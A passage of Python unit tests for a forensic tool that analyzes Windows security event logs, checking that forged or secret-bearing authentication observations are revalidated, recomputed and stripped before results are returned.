    assert details["raw_events_not_returned"] is True
    assert details["message_not_parsed"] is True
    assert details["xml_not_parsed"] is True
    assert details["structured_fields_are_export_observations"] is True
    assert details["passwords_and_authentication_material_not_returned"] is True
    assert details["authentication_status_semantics_closed"] is True
    assert details["authentication_status_semantics_server_recomputed"] is True
    assert details["authentication_status_semantics_not_credential_verdict"] is True
    assert details["authentication_failure_bursts_bounded"] is True
    assert details["authentication_failure_bursts_server_recomputed"] is True
    assert details["authentication_failure_bursts_not_attack_verdict"] is True
    assert details["authentication_failure_duplicate_exports_not_deduplicated"] is True
    assert details["authentication_failure_group_dimensions_overlap"] is True
    assert details["authentication_failure_burst_analysis"]["candidate_count"] == 0
    assert details["authentication_failure_then_success_bounded"] is True
    assert details["authentication_failure_then_success_server_recomputed"] is True
    assert details["authentication_failure_then_success_not_credential_verdict"] is True
    assert details["authentication_failure_then_success_strictly_ordered"] is True
    assert details["authentication_failure_then_success_same_target_context_required"] is True
    assert (
        details[
            "authentication_failure_then_success_duplicate_exports_not_deduplicated"
        ]
        is True
    )
    assert details["authentication_failure_then_success_analysis"]["candidate_count"] == 0
    assert details["native_evtx_not_consumed"] is True
    assert details["derived_artifacts_not_used_as_authority"] is True
    assert details["commands_not_executed"] is True
    assert details["event_ids_are_query_hints"] is True
    assert details["no_match_is_not_historical_absence"] is True
    assert details["source_tool_call_id"] == "AGTC-WINDOWS-EVENT-ANALYZE"
    assert {item["event_id"] for item in details["query_matches"]} == {4625, 4688}
    assert {
        item["category"] for item in details["security_observations"]
    } == {
        "authentication_failure",
        "authentication_success",
        "process_creation",
    }
    failure = next(
        item
        for item in details["authentication_observations"]
        if item["category"] == "authentication_failure"
    )
    assert failure["details"] == {
        "target_user": "svc-finance",
        "target_domain": "FINANCE",
        "logon_type": 3,
        "source_ip": "203.0.113.23",
        "source_port": 51844,
        "workstation_name": "FIN-WS-023",
        "authentication_package": "NTLM",
        "status": "0xC000006D",
        "sub_status": "0xC000006A",
        "logon_type_label": "network",
        "status_semantic": "bad_username_or_authentication_information",
        "sub_status_semantic": "bad_password",
    }
    assert failure["present_fields"] == [
        "target_user",
        "target_domain",
        "logon_type",
        "source_ip",
        "source_port",
        "workstation_name",
        "authentication_package",
        "status",
        "sub_status",
    ]
    assert failure["invalid_fields"] == []
    assert failure["ambiguous_fields"] == []
    coverage = details["coverage"][0]
    assert coverage["authentication_event_count"] == 2
    assert coverage["structured_authentication_event_count"] == 2
    assert coverage["structured_authentication_missing_count"] == 0
    assert coverage["structured_authentication_invalid_field_count"] == 0
    assert coverage["structured_authentication_ambiguous_field_count"] == 0
    anchors = [
        item["record_anchor"]
        for item in [
            *details["query_matches"],
            *details["security_observations"],
            *details["authentication_observations"],
        ]
    ]
    assert all(item["evidence_id"].startswith("EV-") for item in anchors)
    assert all(item["record_index"] >= 1 for item in anchors)
    assert any(item["computer"] == "WIN-FIN-023" for item in anchors)
    serialized = json.dumps(details)
    for forbidden in (
        '"message":',
        '"record_id":',
        "message-only-user",
        "message-only-success",
        "198.51.100.250",
        "WindowsPowerShell",
        "powershell.exe",
        "991201",
        str(runtime.traceusb_home),
    ):
        assert forbidden not in serialized
    assert list_tasks(runtime, case_id) == before["tasks"]
    assert read_graph(runtime, case_id) == before["graph"]
    assert list_audit_events(runtime, case_id) == before["audits"]
    assert list_commands(runtime, case_id) == before["commands"]
    assert list_evidence(runtime, case_id) == before["evidence"]


def test_windows_event_model_projection_revalidates_structured_authentication(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
):
    from app.services import investigation_tools

    secret = "minimax-secret-auth-projection"
    monkeypatch.setenv("MiniMax_API_KEY", secret)
    case_id = "CASE-20260815-WINDOWS-EVENT-PROJECTION"
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    event_source = (
        Path(__file__).resolve().parents[2]
        / "samples"
        / "scenarios"
        / "multi-hop-trace-001"
        / "14_windows_security_events.json"
    )
    evidence = import_evidence_path(
        runtime,
        case_id,
        event_source,
        "windows_event_log",
    )
    real_result = investigation_tools.analyze_windows_events_scoped(
        runtime,
        case_id,
        evidence_ids=(evidence.evidence_id,),
        event_id_hints=(4625,),
    )
    valid = deepcopy(real_result["authentication_observations"][0])
    valid["evidence_refs"] = ["EV-FORGED-CROSS-ANCHOR"]
    valid["details"] = {
        "target_user": "  projected-user  ",
        "target_domain": "MUST-NOT-RETURN-AMBIGUOUS",
        "logon_type": "10",
        "logon_type_label": "forged-label",
        "source_ip": "2001:0DB8:0:0:0:0:0:77",
        "source_port": 70000,
        "status": "3221225581",
        "sub_status": "0",
        "status_semantic": "forged-status-semantic",
        "sub_status_semantic": "forged-sub-status-semantic",
        "password": secret,
    }
    valid["present_fields"] = ["password", "logon_type_label"]
    valid["invalid_fields"] = ["password", 7]
    valid["ambiguous_fields"] = ["target_domain", "password"]
    category_mismatch = deepcopy(valid)
    category_mismatch["record_anchor"]["event_id"] = 4624
    cross_evidence_anchor = deepcopy(valid)
    cross_evidence_anchor["record_anchor"]["evidence_id"] = (
        "EV-FORGED-CROSS-CASE"
    )
    wrong_context = deepcopy(valid)
    wrong_context["record_anchor"]["provider"] = "Unrelated Provider"
    invalid_anchor = deepcopy(valid)
    invalid_anchor["record_anchor"]["record_index"] = 0
    forged = deepcopy(real_result)
    forged["authentication_observations"] = [
        valid,
        category_mismatch,
        cross_evidence_anchor,
        wrong_context,
        invalid_anchor,
    ]
    forged["summary"]["authentication_observation_count"] = 5

    monkeypatch.setattr(
        investigation_tools,
        "analyze_windows_events_scoped",
        lambda *_args, **_kwargs: forged,
    )
    registry = InvestigationToolRegistry(runtime)
    outcome = registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {
                "evidence_ids": [evidence.evidence_id],
                "event_id_hints": [4625],
            },
        ),
        runtime_tool_call_id="AGTC-WINDOWS-EVENT-PROJECTION",
    )

    assert outcome.status.value == "completed"
    details = outcome.details
    assert details["schema_version"] == "traceusb.windows_event_analysis.v5"
    assert details["authentication_observation_count"] == 5
    assert details["returned_authentication_observation_count"] == 1
    assert details["authentication_observations_truncated"] is True
    observation = details["authentication_observations"][0]
    assert observation["evidence_refs"] == [evidence.evidence_id]
    assert observation["record_anchor"]["evidence_id"] == evidence.evidence_id
    assert observation["details"] == {
        "target_user": "projected-user",
        "logon_type": 10,
        "source_ip": "2001:db8::77",
        "status": "0xC000006D",
        "sub_status": "0x00000000",
        "logon_type_label": "remote_interactive",
        "status_semantic": "bad_username_or_authentication_information",
        "sub_status_semantic": "no_additional_status",
    }
    assert observation["present_fields"] == [
        "target_user",
        "logon_type",
        "source_ip",
        "status",
        "sub_status",
    ]
    assert observation["invalid_fields"] == ["source_port"]
    assert observation["ambiguous_fields"] == ["target_domain"]
    serialized = json.dumps(details)
    for forbidden in (
        secret,
        "MUST-NOT-RETURN-AMBIGUOUS",
        "forged-label",
        "forged-status-semantic",
        "forged-sub-status-semantic",
        "EV-FORGED-CROSS-ANCHOR",
        "EV-FORGED-CROSS-CASE",
        '"password":',
    ):
        assert forbidden not in serialized


def test_windows_event_failure_bursts_are_recomputed_from_valid_observations(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
):
    from app.services import investigation_tools

    case_id = "CASE-20260815-WINDOWS-EVENT-BURSTS"
    runtime = RuntimePaths.from_home(tmp_path)
    create_case_workspace(runtime, case_id, "Synthetic Burst", "Synthetic Lab")
    source = tmp_path / "synthetic-auth-bursts.json"
    source.write_text(
        json.dumps(
            [
                {
                    "TimeCreated": f"2026-08-15T00:0{index}:00Z",
                    "Id": 4625,
                    "ProviderName": "Microsoft-Windows-Security-Auditing",
                    "LogName": "Security",
                    "MachineName": "TRACEUSB-BURST-SYNTHETIC",
                    "RecordId": index + 1,
                    "EventData": {
                        "TargetUserName": "synthetic-burst-user",
                        "IpAddress": "203.0.113.77",
                    },
                }
                for index in range(3)
            ]
        ),
        encoding="utf-8",
    )
    evidence = import_evidence_path(
        runtime,
        case_id,
        source,
        "windows_event_log",
    )
    real_result = investigation_tools.analyze_windows_events_scoped(
        runtime,
        case_id,
        evidence_ids=(evidence.evidence_id,),
    )
    forged = deepcopy(real_result)
    forged["authentication_failure_burst_analysis"] = {
        "candidate_count": 999,
        "candidates": [
            {
                "candidate_id": "FORGED-BURST-ID",
                "group_type": "password_spray",
                "verdict": "credential_compromise",
                "evidence_refs": ["EV-FORGED-BURST"],
            }
        ],
    }
    forged["summary"]["authentication_failure_burst_candidate_count"] = 999
    monkeypatch.setattr(
        investigation_tools,
        "analyze_windows_events_scoped",
        lambda *_args, **_kwargs: forged,
    )

    registry = InvestigationToolRegistry(runtime)
    outcome = registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {"evidence_ids": [evidence.evidence_id]},
        ),
    )

    bursts = outcome.details["authentication_failure_burst_analysis"]
    assert bursts["candidate_count"] == 3
    assert bursts["returned_candidate_count"] == 3
    assert {item["group_type"] for item in bursts["candidates"]} == {
        "source_ip",
        "target_user",
        "source_ip_target_user",
    }
    assert all(item["event_count"] == 3 for item in bursts["candidates"])
    assert all(item["advisory"] is True for item in bursts["candidates"])
    assert all(item["confirmed_fact"] is False for item in bursts["candidates"])
    serialized = json.dumps(outcome.details)
    for forbidden in (
        "FORGED-BURST-ID",
        "password_spray",
        "credential_compromise",
        "EV-FORGED-BURST",
    ):
        assert forbidden not in serialized

    duplicate_only = deepcopy(real_result)
    first_observation = deepcopy(real_result["authentication_observations"][0])
    duplicate_only["authentication_observations"] = [
        first_observation,
        deepcopy(first_observation),
        deepcopy(first_observation),
    ]
    duplicate_only["summary"]["authentication_observation_count"] = 3
    monkeypatch.setattr(
        investigation_tools,
        "analyze_windows_events_scoped",
        lambda *_args, **_kwargs: duplicate_only,
    )
    duplicate_registry = InvestigationToolRegistry(runtime)
    duplicate_outcome = duplicate_registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        duplicate_registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {"evidence_ids": [evidence.evidence_id]},
        ),
    )
    duplicate_bursts = duplicate_outcome.details[
        "authentication_failure_burst_analysis"
    ]
    assert duplicate_bursts["duplicate_observation_id_count"] == 2
    assert duplicate_bursts["candidate_count"] == 0
    assert duplicate_bursts["scan_complete"] is False

    over_limit = deepcopy(real_result)
    over_limit_observations = []
    for index in range(65):
        observation = deepcopy(first_observation)
        record_uid = f"runtime-over-limit-{index}"
        observation["record_anchor"]["record_index"] = index + 1
        observation["record_anchor"]["record_uid"] = record_uid
        observation["record_anchor"]["event_time"] = (
            f"2026-08-15T{index // 60:02d}:{index % 60:02d}:00+00:00"
        )
        observation["observation_id"] = "WEAUTH-" + sha256(
            f"{record_uid}\x1fauthentication_failure".encode("utf-8")
        ).hexdigest()[:20].upper()
        over_limit_observations.append(observation)
    over_limit["authentication_observations"] = over_limit_observations
    over_limit["summary"]["authentication_observation_count"] = 65
    monkeypatch.setattr(
        investigation_tools,
        "analyze_windows_events_scoped",
        lambda *_args, **_kwargs: over_limit,
    )
    over_limit_registry = InvestigationToolRegistry(runtime)
    over_limit_outcome = over_limit_registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        over_limit_registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {"evidence_ids": [evidence.evidence_id]},
        ),
    )
    over_limit_bursts = over_limit_outcome.details[
        "authentication_failure_burst_analysis"
    ]
    assert over_limit_outcome.details["authentication_observations_truncated"] is True
    assert over_limit_bursts["input_observation_count"] == 64
    assert over_limit_bursts["scan_complete"] is False
    assert "source_authentication_observations_incomplete" in over_limit_bursts[
        "limitations"
    ]
    transition = over_limit_outcome.details[
        "authentication_failure_then_success_analysis"
    ]
    assert transition["input_observation_count"] == 64
    assert transition["scan_complete"] is False
    assert "source_authentication_observations_incomplete" in transition[
        "limitations"
    ]


def test_windows_event_failure_then_success_is_runtime_recomputed_and_strict(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
):
    from app.services import investigation_tools

    case_id = "CASE-20260815-WINDOWS-EVENT-TRANSITION"
    runtime = RuntimePaths.from_home(tmp_path)
    create_case_workspace(runtime, case_id, "Synthetic Transition", "Synthetic Lab")
    rows = []
    for index, event_time in enumerate(
        (
            "2026-08-15T00:00:00Z",
            "2026-08-15T00:01:00Z",
            "2026-08-15T00:02:00Z",
        ),
        start=1,
    ):
        rows.append(
            {
                "TimeCreated": event_time,
                "Id": 4625,
                "ProviderName": "Microsoft-Windows-Security-Auditing",
                "LogName": "Security",
                "MachineName": "TRACEUSB-TRANSITION-SYNTHETIC",
                "RecordId": index,
                "EventData": {
                    "TargetUserName": "synthetic-transition-user",
                    "IpAddress": "203.0.113.88",
                },
            }
        )
    rows.append(
        {
            "TimeCreated": "2026-08-15T00:05:00Z",
            "Id": 4624,
            "ProviderName": "Microsoft-Windows-Security-Auditing",
            "LogName": "Security",
            "MachineName": "TRACEUSB-TRANSITION-SYNTHETIC",
            "RecordId": 4,
            "EventData": {
                "TargetUserName": "synthetic-transition-user",
                "IpAddress": "203.0.113.88",
            },
        }
    )
    source = tmp_path / "synthetic-auth-transition.json"
    source.write_text(json.dumps(rows), encoding="utf-8")
    evidence = import_evidence_path(
        runtime,
        case_id,
        source,
        "windows_event_log",
    )
    real_result = investigation_tools.analyze_windows_events_scoped(
        runtime,
        case_id,
        evidence_ids=(evidence.evidence_id,),
    )
    forged = deepcopy(real_result)
    forged["authentication_failure_then_success_analysis"] = {
        "candidate_count": 999,
        "candidates": [
            {
                "candidate_id": "FORGED-TRANSITION-ID",
                "target_computer": "FORGED-COMPUTER",
                "source_ip": "198.51.100.200",
                "target_user": "forged-user",
                "failure_count": 999,
                "success_event_time": "2099-01-01T00:00:00Z",
                "evidence_refs": ["EV-FORGED-TRANSITION"],
                "verdict": "credential_compromise",
            }
        ],
    }
    forged["summary"][
        "authentication_failure_then_success_candidate_count"
    ] = 999
    monkeypatch.setattr(
        investigation_tools,
        "analyze_windows_events_scoped",
        lambda *_args, **_kwargs: forged,
    )

    registry = InvestigationToolRegistry(runtime)
    outcome = registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {"evidence_ids": [evidence.evidence_id]},
        ),
    )

    transition = outcome.details[
        "authentication_failure_then_success_analysis"
    ]
    assert transition["candidate_count"] == 1
    assert transition["returned_candidate_count"] == 1
    candidate = transition["candidates"][0]
    assert candidate == real_result[
        "authentication_failure_then_success_analysis"
    ]["candidates"][0]
    assert candidate["target_computer"] == "TRACEUSB-TRANSITION-SYNTHETIC"
    assert candidate["source_ip"] == "203.0.113.88"
    assert candidate["target_user"] == "synthetic-transition-user"
    assert candidate["failure_count"] == 3
    assert candidate["lookback_duration_seconds"] == 300
    assert candidate["supporting_observation_ids"][-1] == (
        real_result["authentication_observations"][-1]["observation_id"]
    )
    assert candidate["advisory"] is True
    assert candidate["confirmed_fact"] is False
    assert transition["scan_complete"] is True
    assert outcome.details["summary"][
        "authentication_failure_then_success_candidate_count"
    ] == 1
    serialized = json.dumps(outcome.details)
    for forbidden in (
        "FORGED-TRANSITION-ID",
        "FORGED-COMPUTER",
        "198.51.100.200",
        "forged-user",
        "2099-01-01T00:00:00Z",
        "EV-FORGED-TRANSITION",
        "credential_compromise",
    ):
        assert forbidden not in serialized

    failures = [
        deepcopy(item)
        for item in real_result["authentication_observations"]
        if item["category"] == "authentication_failure"
    ]
    success = next(
        deepcopy(item)
        for item in real_result["authentication_observations"]
        if item["category"] == "authentication_success"
    )
    wrong_computer = deepcopy(success)
    wrong_computer["record_anchor"]["computer"] = "TRACEUSB-OTHER-COMPUTER"
    wrong_source = deepcopy(success)
    wrong_source["details"]["source_ip"] = "203.0.113.89"
    wrong_user = deepcopy(success)
    wrong_user["details"]["target_user"] = "other-transition-user"
    wrong_category = deepcopy(success)
    wrong_category["category"] = "authentication_failure"
    wrong_evidence = deepcopy(success)
    wrong_evidence["record_anchor"]["evidence_id"] = "EV-FORGED-CROSS-CASE"
    wrong_id = deepcopy(success)
    wrong_id["observation_id"] = "WEAUTH-00000000000000000000"
    invalid_anchor = deepcopy(success)
    invalid_anchor["record_anchor"]["record_index"] = 0
    strict_result = deepcopy(real_result)
    strict_result["authentication_observations"] = [
        *failures,
        wrong_computer,
        wrong_source,
        wrong_user,
        wrong_category,
        wrong_evidence,
        wrong_id,
        invalid_anchor,
    ]
    strict_result["summary"]["authentication_observation_count"] = 10
    monkeypatch.setattr(
        investigation_tools,
        "analyze_windows_events_scoped",
        lambda *_args, **_kwargs: strict_result,
    )
    strict_outcome = InvestigationToolRegistry(runtime).execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        InvestigationToolRegistry(runtime).validate(
            "windows_event_analyze",
            "1.0.0",
            {"evidence_ids": [evidence.evidence_id]},
        ),
    )
    strict_transition = strict_outcome.details[
        "authentication_failure_then_success_analysis"
    ]
    assert strict_transition["candidate_count"] == 0
    assert strict_outcome.details["authentication_observations_truncated"] is True
    assert strict_transition["scan_complete"] is False

    duplicate_result = deepcopy(real_result)
    duplicate_result["authentication_observations"] = [
        failures[0],
        deepcopy(failures[0]),
        deepcopy(failures[0]),
        success,
    ]
    duplicate_result["summary"]["authentication_observation_count"] = 4
    monkeypatch.setattr(
        investigation_tools,
        "analyze_windows_events_scoped",
        lambda *_args, **_kwargs: duplicate_result,
    )
    duplicate_registry = InvestigationToolRegistry(runtime)
    duplicate_outcome = duplicate_registry.execute(
        "windows_event_analyze",
        "1.0.0",
        case_id,
        duplicate_registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {"evidence_ids": [evidence.evidence_id]},
        ),
    )
    duplicate_transition = duplicate_outcome.details[
        "authentication_failure_then_success_analysis"
    ]
    assert duplicate_transition["duplicate_observation_id_count"] == 2
    assert duplicate_transition["candidate_count"] == 0
    assert duplicate_transition["scan_complete"] is False


def test_windows_evtx_parse_uses_fixed_converter_and_returns_portable_artifacts(
    tmp_path: Path,
):
    case_id = "CASE-20260727-RUNTIME-EVTX"
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    source = tmp_path / "runtime-native.evtx"
    source.write_bytes(b"ElfFile\x00TraceUSB Runtime EVTX")
    evidence = import_evidence_path(
        runtime,
        case_id,
        source,
        "windows_event_log",
    )
    converter_calls: list[tuple[Path, int]] = []

    def fake_converter(evtx_path: Path, max_events: int) -> EvtxConversionResult:
        converter_calls.append((evtx_path, max_events))
        return EvtxConversionResult(
            status="converted",
            rows=[
                {
                    "TimeCreated": "2026-07-27T01:02:03Z",
                    "Id": 4625,
                    "ProviderName": "Microsoft-Windows-Security-Auditing",
                    "LevelDisplayName": "Information",
                    "LogName": "Security",
                    "MachineName": "WIN-LAB-01",
                    "RecordId": 7,
                    "Message": "Synthetic secret-bearing raw event message",
                    "EventData": {
                        "TargetUserName": "svc-native-runtime",
                        "TargetDomainName": "LAB",
                        "LogonType": "3",
                        "IpAddress": "203.0.113.45",
                        "IpPort": "51432",
                        "AuthenticationPackageName": "NTLM",
                        "Status": "0xC000006D",
                        "SubStatus": "0xC000006A",
                    },
                    "EventDataExtractionStatus": "extracted",
                }
            ],
        )

    registry = InvestigationToolRegistry(
        runtime,
        evtx_converter_runner=fake_converter,
    )
    arguments = registry.validate(
        "windows_evtx_parse",
        "1.0.0",
        {"evidence_id": evidence.evidence_id, "max_events": 25},
    )
    outcome = registry.execute(
        "windows_evtx_parse",
        "1.0.0",
        case_id,
        arguments,
        runtime_tool_call_id="AGTC-RUNTIME-EVTX-PARSE",
    )

    assert outcome.status.value == "completed"
    assert converter_calls == [(Path(evidence.stored_abs_path), 25)]
    assert outcome.evidence_refs == [evidence.evidence_id]
    assert [item.kind for item in outcome.artifact_refs] == [
        "windows_evtx_converted_json",
        "windows_event_parsed_json",
    ]
    assert all(
        runtime.abs_from_rel(item.rel_path).is_file()
        for item in outcome.artifact_refs
    )
    assert len(outcome.audit_refs) == 2
    assert outcome.side_effects.model_dump() == {
        "writes_case_db": False,
        "writes_files": True,
        "writes_audit": True,
        "calls_llm": False,
        "executes_command": True,
    }
    assert outcome.details == {
        "content_type": "windows_evtx_parse",
        "schema_version": "traceusb.windows_evtx_parse.v5",
        "source_evidence_id": evidence.evidence_id,
        "max_events": 25,
        "conversion_status": "converted",
        "parse_status": "parsed",
        "event_count": 1,
        "skipped_count": 0,
        "truncated": False,
        "converter_name": "windows_evtx_get_winevent_v2",
        "parser_name": "windows_event_export_v1",
        "timeline_projection_created": True,
        "authentication_analysis": {
                "schema_version": "traceusb.windows_evtx_authentication_projection.v4",
            "candidate_event_count": 1,
            "returned_observation_count": 1,
            "observations_truncated": False,
            "projection_complete": True,
            "structured_event_count": 1,
            "structured_missing_count": 0,
            "invalid_field_count": 0,
            "ambiguous_field_count": 0,
            "skipped_record_count": 0,
            "event_parse_truncated": False,
            "extraction_status_counts": {
                "extracted": 1,
                "missing": 0,
                "failed": 0,
                "unreported": 0,
            },
            "observations": [
                {
                    "observation_id": outcome.details["authentication_analysis"][
                        "observations"
                    ][0]["observation_id"],
                    "category": "authentication_failure",
                    "record_anchor": {
                        "evidence_id": evidence.evidence_id,
                        "record_index": 1,
                        "record_uid": outcome.details["authentication_analysis"][
                            "observations"
                        ][0]["record_anchor"]["record_uid"],
                        "event_time": "2026-07-27T01:02:03+00:00",
                        "time_uncertain": False,
                        "event_id": 4625,
                        "channel": "Security",
                        "provider": "Microsoft-Windows-Security-Auditing",
                        "computer": "WIN-LAB-01",
                        "level": "Information",
                    },
                    "evidence_refs": [evidence.evidence_id],
                    "details": {
                        "target_user": "svc-native-runtime",
                        "target_domain": "LAB",
                        "logon_type": 3,
                        "source_ip": "203.0.113.45",
                        "source_port": 51432,
                        "authentication_package": "NTLM",
                        "status": "0xC000006D",
                        "sub_status": "0xC000006A",
                        "logon_type_label": "network",
                        "status_semantic": "bad_username_or_authentication_information",
                        "sub_status_semantic": "bad_password",
                    },
                    "present_fields": [
                        "target_user",
                        "target_domain",
                        "logon_type",
                        "source_ip",
                        "source_port",
                        "authentication_package",
                        "status",
                        "sub_status",
                    ],
                    "invalid_fields": [],
                    "ambiguous_fields": [],
                    "advisory": True,
                    "confirmed_fact": False,
                }
            ],
                "authentication_failure_burst_analysis": {
                "schema_version": "traceusb.windows_authentication_failure_bursts.v1",
                "window_seconds": 300,
                "minimum_event_count": 3,
                "max_candidates": 32,
                "max_supporting_observation_ids": 16,
                "input_observation_count": 1,
                "failure_observation_count": 1,
                "eligible_failure_observation_count": 1,
                "invalid_observation_count": 0,
                "duplicate_observation_id_count": 0,
                "time_unusable_observation_count": 0,
                "group_key_missing_observation_count": 0,
                "candidate_count": 0,
                "returned_candidate_count": 0,
                "candidates_truncated": False,
                "candidates": [],
                "scan_complete": True,
                "limitations": [],
                "same_observation_id_deduplicated": True,
                "duplicate_exports_not_deduplicated": True,
                "group_dimensions_overlap": True,
                "no_candidate_is_not_historical_absence": True,
                "advisory": True,
                    "confirmed_fact": False,
                },
                "authentication_failure_then_success_analysis": {
                    "schema_version": "traceusb.windows_authentication_failure_then_success_candidates.v1",
                    "lookback_seconds": 300,
                    "minimum_failure_count": 3,
                    "max_candidates": 32,
                    "max_supporting_observation_ids": 16,
                    "input_observation_count": 1,
                    "failure_observation_count": 1,
                    "success_observation_count": 0,
                    "eligible_observation_count": 1,
                    "invalid_observation_count": 0,
                    "duplicate_observation_id_count": 0,
                    "time_unusable_observation_count": 0,
                    "group_key_missing_observation_count": 0,
                    "candidate_count": 0,
                    "returned_candidate_count": 0,
                    "candidates_truncated": False,
                    "candidates": [],
                    "scan_complete": True,
                    "limitations": [],
                    "same_observation_id_deduplicated": True,
                    "duplicate_exports_not_deduplicated": True,
                    "strictly_ordered": True,
                    "same_target_context_required": True,
                    "overlapping_success_candidates_possible": True,
                    "no_candidate_is_not_historical_absence": True,
                    "advisory": True,
                    "confirmed_fact": False,
                },
            "scan_complete": True,
            "limitations": [],
            "no_event_is_not_historical_absence": True,
            "advisory": True,
            "confirmed_fact": False,
            "authentication_failure_bursts_bounded": True,
            "authentication_failure_bursts_server_recomputed": True,
            "authentication_failure_bursts_not_attack_verdict": True,
            "authentication_failure_duplicate_exports_not_deduplicated": True,
                "authentication_failure_group_dimensions_overlap": True,
                "authentication_failure_then_success_bounded": True,
                "authentication_failure_then_success_server_recomputed": True,
                "authentication_failure_then_success_not_credential_verdict": True,
                "authentication_failure_then_success_strictly_ordered": True,
                "authentication_failure_then_success_same_target_context_required": True,
                "authentication_failure_then_success_duplicate_exports_not_deduplicated": True,
        },
        "raw_events_not_returned": True,
        "event_data_xml_parsed_by_fixed_converter": True,
        "message_not_parsed_for_authentication": True,
        "raw_xml_not_returned": True,
        "event_data_fields_closed": True,
        "passwords_and_authentication_material_not_returned": True,
        "authentication_status_semantics_closed": True,
        "authentication_status_semantics_server_recomputed": True,
        "authentication_status_semantics_not_credential_verdict": True,
        "authentication_failure_bursts_bounded": True,
        "authentication_failure_bursts_server_recomputed": True,
        "authentication_failure_bursts_not_attack_verdict": True,
        "authentication_failure_duplicate_exports_not_deduplicated": True,
        "authentication_failure_group_dimensions_overlap": True,
        "authentication_failure_then_success_bounded": True,
        "authentication_failure_then_success_server_recomputed": True,
        "authentication_failure_then_success_not_credential_verdict": True,
        "authentication_failure_then_success_strictly_ordered": True,
        "authentication_failure_then_success_same_target_context_required": True,
        "authentication_failure_then_success_duplicate_exports_not_deduplicated": True,
        "arbitrary_command_not_accepted": True,
        "confirmed_fact": False,
        "source_tool_call_id": "AGTC-RUNTIME-EVTX-PARSE",
    }
    serialized = json.dumps(outcome.model_dump(mode="json"), ensure_ascii=False)
    assert "Synthetic secret-bearing raw event message" not in serialized
    assert str(runtime.traceusb_home) not in serialized
    assert list_commands(runtime, case_id) == []
    assert len(list_evidence(runtime, case_id)) >= 1


def test_windows_evtx_authentication_projection_revalidates_model_authority(
    tmp_path: Path,
):
    case_id = "CASE-20260815-RUNTIME-EVTX-MUTATION"
    runtime = RuntimePaths.from_home(tmp_path)
    run_agent_tool(
        runtime,
        case_id,
        "scenario_load",
        {"scenario_id": "multi-hop-trace-001"},
    )
    source = tmp_path / "runtime-native-mutation.evtx"
    source.write_bytes(b"ElfFile\x00TraceUSB Runtime EVTX Mutation")
    evidence = import_evidence_path(
        runtime,
        case_id,
        source,
        "windows_event_log",
    )

    def fake_converter(*_args) -> EvtxConversionResult:
        return EvtxConversionResult(
            status="converted",
            rows=[
                {
                    "TimeCreated": "2026-08-15T01:02:03Z",
                    "Id": 4624,
                    "ProviderName": "Microsoft-Windows-Security-Auditing",
                    "LogName": "Security",
                    "MachineName": "TRACEUSB-MUTATION-SYNTHETIC",
                    "EventData": {
                        "TargetUserName": "safe-native-user",
                        "LogonType": "3",
                        "IpAddress": "2001:db8::55",
                    },
                    "EventDataExtractionStatus": "extracted",
                }
            ],
        )

    registry = InvestigationToolRegistry(
        runtime,
        evtx_converter_runner=fake_converter,
    )
    outcome = registry.execute(
        "windows_evtx_parse",
        "1.0.0",
        case_id,
        registry.validate(
            "windows_evtx_parse",
            "1.0.0",
            {"evidence_id": evidence.evidence_id, "max_events": 5},
        ),
    )
    parsed_ref = next(
        item
        for item in outcome.artifact_refs
        if item.kind == "windows_event_parsed_json"
    )
    parsed_payload = json.loads(
        runtime.abs_from_rel(parsed_ref.rel_path).read_text(encoding="utf-8")
    )
    raw = deepcopy(parsed_payload["authentication_analysis"])
    original = raw["authentication_observations"][0]
    forged_label = deepcopy(original)
    forged_label["details"]["logon_type_label"] = "forged-label"
    forged_label["details"]["password"] = "projection-secret"
    forged_label["present_fields"].append("password")
    forged_evidence = deepcopy(original)
    forged_evidence["record_anchor"]["evidence_id"] = "EV-FORGED-NATIVE"
    forged_id = deepcopy(original)
    forged_id["observation_id"] = "WEAUTH-00000000000000000000"
    raw["authentication_observations"] = [
        original,
        forged_label,
        forged_evidence,
        forged_id,
    ]
    raw["extraction_status_counts"] = {
        "extracted": 4,
        "missing": 0,
        "failed": 0,
        "unreported": 0,
    }
    raw["authentication_failure_burst_analysis"] = {
        "candidate_count": 999,
        "candidates": [{"candidate_id": "FORGED-NATIVE-BURST"}],
    }

    projected = _windows_evtx_authentication_model_details(
        raw,
        ("projection-secret",),
        allowed_evidence_id=evidence.evidence_id,
    )

    assert projected["candidate_event_count"] == 4
    assert projected["returned_observation_count"] == 2
    assert projected["projection_complete"] is False
    assert projected["scan_complete"] is False
    assert projected["limitations"] == ["authentication_projection_invalid"]
    assert all(
        item["details"] == {
            "target_user": "safe-native-user",
            "logon_type": 3,
            "source_ip": "2001:db8::55",
            "logon_type_label": "network",
        }
        for item in projected["observations"]
    )
    serialized = json.dumps(projected)
    for forbidden in (
        "forged-label",
        "projection-secret",
        "EV-FORGED-NATIVE",
        "FORGED-NATIVE-BURST",
    ):
        assert forbidden not in serialized

    invalid_counts = deepcopy(raw)
    invalid_counts["extraction_status_counts"]["extracted"] = 999
    count_projection = _windows_evtx_authentication_model_details(
        invalid_counts,
        (),
        allowed_evidence_id=evidence.evidence_id,
    )
    assert count_projection["extraction_status_counts"] == {
        "extracted": 0,
        "missing": 0,
        "failed": 0,
        "unreported": 4,
    }
    assert count_projection["scan_complete"] is False
    assert count_projection["limitations"] == [
        "event_data_extraction_status_unreported",
        "authentication_projection_invalid",
    ]


def test_windows_evtx_parse_rejects_invalid_authority_before_converter(
    tmp_path: Path,
):
